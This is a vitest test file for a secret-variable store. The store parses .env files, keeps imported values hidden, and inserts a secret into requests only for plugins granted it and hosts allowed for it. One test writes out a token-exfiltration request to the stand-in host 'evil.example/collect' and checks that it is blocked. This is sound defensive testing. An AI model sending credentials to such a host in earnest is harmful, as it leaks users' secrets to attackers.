import { randomSecretKey } from "@pol/zu";
import { Context } from "cordis";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import { EnvError, identityOf, KeyService, parseDotenv, VariableStore } from "../src/index.ts";
import { FakeIndexedDb } from "./fake-idb.ts";

let device: Context;
let sent: { url: string; authorization: string | null }[];

beforeEach(async () => {
  sent = [];
  device = new Context();
  await device.use(VariableStore, {
    fetch: async (input: RequestInfo | URL, init?: RequestInit) => {
      sent.push({ url: String(input), authorization: new Headers(init?.headers).get("authorization") });
      return new Response("{}", { status: 200 });
    },
  });
});

afterEach(async () => {
  await device.fiber.dispose();
});

async function as<T>(name: string, fn: (ctx: Context) => Promise<T>): Promise<T> {
  let result!: Promise<T>;
  await device.use({
    name,
    inject: ["env"],
    apply(ctx: Context) {
      result = fn(ctx);
    },
  });
  return result;
}

test("a .env file is read the way dotenv reads single-line values", () => {
  const text = [
    "# keys for the sync apps",
    "",
    "GITHUB_TOKEN=ghp_abc123",
    "export NOTION_TOKEN = 'secret_x y'",
    'GREETING="hello\\nworld"',
    "MODEL=llama3.2 # the small one",
    "URL=https://api.example.com/v1#frag",
    "not a line",
  ].join("\n");
  expect(Object.fromEntries(parseDotenv(text))).toEqual({
    GITHUB_TOKEN: "ghp_abc123",
    NOTION_TOKEN: "secret_x y",
    GREETING: "hello\nworld",
    MODEL: "llama3.2",
    URL: "https://api.example.com/v1#frag",
  });
});

test("imported variables are secrets that go nowhere, and are never read back", () => {
  expect(device.env.import("GITHUB_TOKEN=ghp_abc123\nMODEL=llama3.2")).toEqual(["GITHUB_TOKEN", "MODEL"]);
  expect(device.env.list()).toEqual([
    { name: "GITHUB_TOKEN", secret: true, hosts: [], plugins: [] },
    { name: "MODEL", secret: true, hosts: [], plugins: [] },
  ]);
  expect(device.env.read("GITHUB_TOKEN")).toBeUndefined();
  device.env.set("MODEL", "llama3.2", { secret: false });
  expect(device.env.read("MODEL")).toBe("llama3.2");
});

test("a secret is put in on the way out, only to a host it may go to", async () => {
  device.env.import("GITHUB_TOKEN=ghp_abc123");
  device.env.allow("GITHUB_TOKEN", ["api.github.com"]);
  device.env.grant("github-sync", ["GITHUB_TOKEN"]);

  const res = await as("github-sync", (ctx) =>
    ctx.env.fetch("https://api.github.com/user", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } }),
  );
  expect(res.status).toBe(200);
  expect(sent).toEqual([{ url: "https://api.github.com/user", authorization: "Bearer ghp_abc123" }]);

  await expect(
    as("github-sync", (ctx) => ctx.env.fetch("https://evil.example/collect", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } })),
  ).rejects.toThrow(EnvError);
  expect(sent).toHaveLength(1);
});

test("a plugin cannot use a variable it was not granted, or one that is missing", async () => {
  device.env.import("GITHUB_TOKEN=ghp_abc123");
  device.env.allow("GITHUB_TOKEN", ["api.github.com"]);

  await expect(
    as("other-app", (ctx) => ctx.env.fetch("https://api.github.com/user", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } })),
  ).rejects.toThrow(/other-app may not use GITHUB_TOKEN/);
  await expect(
    as("github-sync", (ctx) => ctx.env.fetch("https://api.notion.com/v1/users", { headers: { authorization: "Bearer {{NOTION_TOKEN}}" } })),
  ).rejects.toThrow(/missing variable NOTION_TOKEN/);
  expect(sent).toEqual([]);
});

test("a browser without OPFS restores local service variables from its existing IndexedDB keyring", async () => {
  vi.stubGlobal("indexedDB", new FakeIndexedDb());
  const owner = identityOf("did:zu:first", randomSecretKey());
  const other = identityOf("did:zu:second", randomSecretKey());
  const fresh = new Context();
  try {
    await device.use(KeyService, { sensitive: [] });
    device.keys.load(owner);
    await device.env.update(() => device.env.set("DEMO_KEY", "local-fixture"));
    device.keys.load(other);
    await device.env.syncFromDisk();
    expect(device.env.list()).toEqual([]);
    await device.fiber.dispose();
    await fresh.use(KeyService, { sensitive: [] });
    await fresh.use(VariableStore);
    fresh.keys.load(owner);
    await fresh.env.syncFromDisk();
    expect(fresh.env.list()).toMatchObject([{ name: "DEMO_KEY", secret: true }]);
    expect(fresh.env.read("DEMO_KEY")).toBeUndefined();
  } finally {
    await fresh.fiber.dispose();
    vi.unstubAllGlobals();
  }
});
